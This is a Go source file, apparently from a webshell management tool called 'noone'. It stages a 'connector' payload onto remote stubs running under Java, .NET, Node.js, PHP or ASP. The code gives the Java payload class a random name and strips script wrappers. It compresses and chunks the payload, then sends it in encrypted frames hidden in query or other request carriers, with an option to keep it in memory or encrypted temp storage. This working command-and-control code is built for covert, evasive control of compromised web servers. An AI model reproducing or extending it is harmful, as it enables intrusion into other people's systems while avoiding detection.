package bootstrap

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"fmt"
	"strings"
	"time"

	"noone/internal/assets"
	"noone/internal/comm/envelope"
	"noone/internal/comm/traffic"
	"noone/internal/javaclass"
)

const (
	RuntimeJava   uint8 = 1
	RuntimeDotNet uint8 = 2
	RuntimeNodeJS uint8 = 3
	RuntimePHP    uint8 = 4
	RuntimeASP    uint8 = 5

	CapPersistMemory        uint8 = 0x01
	CapPersistEncryptedTemp uint8 = 0x02
	CapGzipAccepted         uint8 = 0x04

	OpStageChunk      uint8 = 0x01
	OpStageInlineExec uint8 = 0x02

	ChallengeSize = 24
	StageHeadSize = 56
	MaxRawBytes   = 262144
	MaxChunks     = 64

	FlagChallenge = envelope.FlagResponse | envelope.FlagBootstrap | envelope.FlagError
	FlagStageAck  = envelope.FlagResponse | envelope.FlagBootstrap
)

var (
	ErrInvalidChallenge             = errors.New("bootstrap: invalid challenge")
	ErrInvalidStageAck              = errors.New("bootstrap: invalid stage acknowledgement")
	ErrBootstrapPersistenceRequired = errors.New("bootstrap: persistent connector storage is required for non-body carriers")
	ErrBootstrapRejected            = errors.New("bootstrap: endpoint rejected connector staging")
	ErrBootstrapRetryRejected       = errors.New("bootstrap: connector was not active after staging")
)

type Challenge struct {
	RuntimeCode   uint8
	StubCaps      uint8
	RuntimeFlags  uint32
	MaxChunkBytes uint32
	StubBootID    [8]byte
}

type ConnectorBundle struct {
	RuntimeCode uint8
	Raw         []byte
	Payload     []byte
	Meta        []byte
	RawSHA256   [32]byte
	Compressed  bool
}

func ParseChallenge(plain []byte) (Challenge, bool) {
	if len(plain) != ChallengeSize || string(plain[:5]) != "NNBS\x01" || plain[7] != 0 {
		return Challenge{}, false
	}
	if plain[5] < RuntimeJava || plain[5] > RuntimeASP {
		return Challenge{}, false
	}
	challenge := Challenge{
		RuntimeCode: plain[5], StubCaps: plain[6],
		RuntimeFlags:  binary.BigEndian.Uint32(plain[8:12]),
		MaxChunkBytes: binary.BigEndian.Uint32(plain[12:16]),
	}
	copy(challenge.StubBootID[:], plain[16:24])
	if challenge.MaxChunkBytes == 0 || challenge.MaxChunkBytes > MaxRawBytes {
		return Challenge{}, false
	}
	return challenge, true
}

func PrepareConnectorBundle(runtimeCode uint8, stubCaps uint8) (ConnectorBundle, error) {
	runtimeName := map[uint8]string{
		RuntimeJava: "java", RuntimeDotNet: "dotnet", RuntimeNodeJS: "nodejs",
		RuntimePHP: "php", RuntimeASP: "asp",
	}[runtimeCode]
	if runtimeName == "" {
		return ConnectorBundle{}, fmt.Errorf("bootstrap: unsupported runtime code %d", runtimeCode)
	}
	artifact, err := assets.ConnectorArtifact(runtimeName)
	if err != nil {
		return ConnectorBundle{}, err
	}
	raw := artifact
	var metadata []byte
	switch runtimeCode {
	case RuntimeJava:
		className, sampleErr := javaclass.SampleClassName("Connector")
		if sampleErr != nil {
			return ConnectorBundle{}, sampleErr
		}
		raw, err = javaclass.RenameClass(raw, className)
		if err != nil {
			return ConnectorBundle{}, fmt.Errorf("bootstrap: rewrite connector class: %w", err)
		}
		metadata = []byte(className)
	case RuntimePHP:
		raw, err = pruneScript(runtimeName, raw)
		if err == nil {
			raw = bytes.TrimSpace(bytes.TrimPrefix(bytes.TrimSpace(raw), []byte("<?php")))
		}
	case RuntimeASP:
		raw, err = pruneScript(runtimeName, raw)
		if err == nil {
			raw = extractASPCore(raw)
		}
	}
	if err != nil {
		return ConnectorBundle{}, err
	}
	if len(raw) == 0 || len(raw) > MaxRawBytes || len(metadata) > 255 {
		return ConnectorBundle{}, fmt.Errorf("bootstrap: connector payload size %d exceeds limits", len(raw))
	}
	bundle := ConnectorBundle{
		RuntimeCode: runtimeCode, Raw: raw, Payload: raw, Meta: metadata,
		RawSHA256: sha256.Sum256(raw),
	}
	if stubCaps&CapGzipAccepted != 0 {
		var compressed bytes.Buffer
		writer := gzip.NewWriter(&compressed)
		if _, err = writer.Write(raw); err == nil {
			err = writer.Close()
		}
		if err != nil {
			return ConnectorBundle{}, fmt.Errorf("bootstrap: compress connector: %w", err)
		}
		if compressed.Len() < len(raw) {
			bundle.Payload = compressed.Bytes()
			bundle.Compressed = true
		}
	}
	if len(bundle.Payload) > MaxRawBytes {
		return ConnectorBundle{}, fmt.Errorf("bootstrap: transfer payload exceeds %d bytes", MaxRawBytes)
	}
	return bundle, nil
}

func pruneScript(runtimeName string, source []byte) ([]byte, error) {
	pruned, err := assets.PruneMuxSource(string(source), true)
	if err != nil {
		return nil, fmt.Errorf("bootstrap: prune %s connector: %w", runtimeName, err)
	}
	return []byte(pruned), nil
}

func extractASPCore(source []byte) []byte {
	const beginAdapter = "// BEGIN HTTP ADAPTER"
	text := string(source)
	if index := strings.Index(text, beginAdapter); index >= 0 {
		text = text[:index]
	}
	text = strings.TrimSpace(text)
	text = strings.TrimPrefix(text, `<%@ Language="JScript" %>`)
	text = strings.TrimSpace(text)
	text = strings.TrimPrefix(text, "<%")
	text = strings.TrimSuffix(strings.TrimSpace(text), "%>")
	return []byte(strings.TrimSpace(text))
}

func ComputeMaxChunkPayload(profile traffic.TrafficProfile, stubMax uint32, metaLen int) int {
	maxPayload := int(stubMax)
	if maxPayload > MaxRawBytes {
		maxPayload = MaxRawBytes
	}
	if traffic.IsBodyCarrier(profile.Request.Carrier.Type) {
		if maxPayload > 196608 {
			maxPayload = 196608
		}
		return maxPayload
	}
	rawFrameBytes := traffic.MaxNonBodyCarrierBytes
	switch profile.Request.Encoding {
	case traffic.EncodingHex:
		rawFrameBytes /= 2
	case traffic.EncodingBase64, traffic.EncodingBase64URL:
		rawFrameBytes = rawFrameBytes / 4 * 3
	}
	if profile.Request.Carrier.Type == traffic.CarrierQuery {
		rawFrameBytes = rawFrameBytes * 3 / 4
	}
	rawFrameBytes -= envelope.MinFrameSize + StageHeadSize + metaLen + 16
	if maxPayload > rawFrameBytes {
		maxPayload = rawFrameBytes
	}
	return maxPayload
}

type ExchangeFunc func(context.Context, []byte) ([]byte, error)

type StageRequest struct {
	Exchange       ExchangeFunc
	Keys           envelope.DerivedKeys
	EndpointID     [envelope.EndpointIDSize]byte
	Profile        traffic.TrafficProfile
	Challenge      Challenge
	OriginalPlain  []byte
	OriginalHeader envelope.Header
	Now            func() time.Time
}

func StageOrInline(ctx context.Context, req StageRequest) ([]byte, error) {
	if req.Exchange == nil || req.Now == nil {
		return nil, fmt.Errorf("bootstrap: exchange and clock are required")
	}
	bundle, err := PrepareConnectorBundle(req.Challenge.RuntimeCode, req.Challenge.StubCaps)
	if err != nil {
		return nil, err
	}
	persistent := req.Challenge.StubCaps&(CapPersistMemory|CapPersistEncryptedTemp) != 0
	if !persistent {
		if !traffic.IsBodyCarrier(req.Profile.Request.Carrier.Type) {
			return nil, ErrBootstrapPersistenceRequired
		}
		return stageInline(ctx, req, bundle)
	}
	chunkCapacity := ComputeMaxChunkPayload(req.Profile, req.Challenge.MaxChunkBytes, len(bundle.Meta))
	if chunkCapacity <= 0 {
		return nil, fmt.Errorf("bootstrap: request carrier has no connector payload capacity")
	}
	totalChunks := (len(bundle.Payload) + chunkCapacity - 1) / chunkCapacity
	if totalChunks > MaxChunks {
		return nil, fmt.Errorf("bootstrap: %d chunks exceed limit %d", totalChunks, MaxChunks)
	}
	var transferID [8]byte
	if _, err = rand.Read(transferID[:]); err != nil {
		return nil, err
	}
	for index := 0; index < totalChunks; index++ {
		end := (index + 1) * chunkCapacity
		if end > len(bundle.Payload) {
			end = len(bundle.Payload)
		}
		payload := encodeStageRequest(OpStageChunk, bundle, transferID, index, totalChunks, bundle.Payload[index*chunkCapacity:end])
		response, stageErr := sendBootstrap(ctx, req, payload)
		if stageErr != nil {
			return nil, stageErr
		}
		header, plain, unpackErr := unpackBootstrap(req.Keys, response, req.OriginalHeader.TraceID, req.Now)
		if unpackErr != nil {
			return nil, unpackErr
		}
		if header.Flags&envelope.FlagError != 0 {
			return nil, stageRejection(plain)
		}
		if header.Flags != FlagStageAck {
			return nil, ErrInvalidStageAck
		}
		completed, ackErr := validateStageAck(plain, index, totalChunks)
		if ackErr != nil {
			return nil, ackErr
		}
		if completed {
			break
		}
	}
	retry, err := packBusiness(req)
	if err != nil {
		return nil, err
	}
	response, err := req.Exchange(ctx, retry)
	if err != nil {
		return nil, err
	}
	header, err := envelope.DecodeHeader(response)
	if err == nil && header.Flags == FlagChallenge {
		return nil, ErrBootstrapRetryRejected
	}
	return response, nil
}

func encodeStageRequest(operation uint8, bundle ConnectorBundle, transferID [8]byte, index int, total int, payload []byte) []byte {
	header := make([]byte, StageHeadSize+len(bundle.Meta))
	copy(header[:5], "NNBS\x01")
	header[5] = operation
	if bundle.Compressed {
		header[6] = 1
	}
	header[7] = byte(len(bundle.Meta))
	copy(header[8:16], transferID[:])
	binary.BigEndian.PutUint16(header[16:18], uint16(index))
	binary.BigEndian.PutUint16(header[18:20], uint16(total))
	binary.BigEndian.PutUint32(header[20:24], uint32(len(bundle.Payload)))
	copy(header[24:56], bundle.RawSHA256[:])
	copy(header[56:], bundle.Meta)
	return append(header, payload...)
}

func stageInline(ctx context.Context, req StageRequest, bundle ConnectorBundle) ([]byte, error) {
	innerWire, err := packBusiness(req)
	if err != nil {
		return nil, err
	}
	var transferID [8]byte
	if _, err = rand.Read(transferID[:]); err != nil {
		return nil, err
	}
	body := make([]byte, 4, 4+len(bundle.Payload)+len(innerWire))
	binary.BigEndian.PutUint32(body, uint32(len(bundle.Payload)))
	body = append(body, bundle.Payload...)
	body = append(body, innerWire...)
	payload := encodeStageRequest(OpStageInlineExec, bundle, transferID, 0, 1, body)
	response, err := sendBootstrap(ctx, req, payload)
	if err != nil {
		return nil, err
	}
	header, plain, err := unpackBootstrap(req.Keys, response, req.OriginalHeader.TraceID, req.Now)
	if err == nil && header.Flags&envelope.FlagBootstrap != 0 {
		if header.Flags&envelope.FlagError != 0 {
			return nil, stageRejection(plain)
		}
		return nil, ErrInvalidStageAck
	}
	return response, nil
}

func sendBootstrap(ctx context.Context, req StageRequest, plain []byte) ([]byte, error) {
	nonce, err := envelope.MakeStatelessNonce(uint32(req.Now().Unix()))
	if err != nil {
		return nil, err
	}
	header := envelope.Header{
		Mode: envelope.ModeUnaryRPC, Flags: envelope.FlagBootstrap,
		EndpointID: req.EndpointID, Nonce: nonce, TraceID: req.OriginalHeader.TraceID,
	}
	wire, err := envelope.PackFrame(req.Keys, header, plain)
	if err != nil {
		return nil, err
	}
	return req.Exchange(ctx, wire)
}

func packBusiness(req StageRequest) ([]byte, error) {
	nonce, err := envelope.MakeStatelessNonce(uint32(req.Now().Unix()))
	if err != nil {
		return nil, err
	}
	header := req.OriginalHeader
	header.EndpointID = req.EndpointID
	header.Nonce = nonce
	return envelope.PackFrame(req.Keys, header, req.OriginalPlain)
}

func unpackBootstrap(keys envelope.DerivedKeys, wire []byte, traceID [envelope.TraceIDSize]byte, nowFunc func() time.Time) (envelope.Header, []byte, error) {
	header, plain, err := envelope.UnpackFrame(keys, wire, envelope.UnpackOptions{
		ExpectResponse: true, NowUnix: uint32(nowFunc().Unix()),
	})
	if err != nil {
		return envelope.Header{}, nil, err
	}
	if header.TraceID != traceID || header.Mode != envelope.ModeUnaryRPC || header.StreamID != 0 {
		return envelope.Header{}, nil, fmt.Errorf("bootstrap: response header mismatch")
	}
	return header, plain, nil
}

func validateStageAck(plain []byte, index int, total int) (bool, error) {
	if len(plain) == 8 && hmac.Equal(plain, []byte{'N', 'N', 'B', 'S', 1, 1, 0, 0}) {
		return true, nil
	}
	if index == total-1 {
		return false, ErrInvalidStageAck
	}
	if len(plain) != 8 || string(plain[:6]) != "NNBS\x01\x00" || int(binary.BigEndian.Uint16(plain[6:8])) != index+1 {
		return false, ErrInvalidStageAck
	}
	return false, nil
}

func stageRejection(plain []byte) error {
	if len(plain) >= 7 && string(plain[:5]) == "NNBS\x01" && plain[5] == 0xff {
		return fmt.Errorf("%w: %s", ErrBootstrapRejected, string(plain[6:]))
	}
	return ErrInvalidStageAck
}
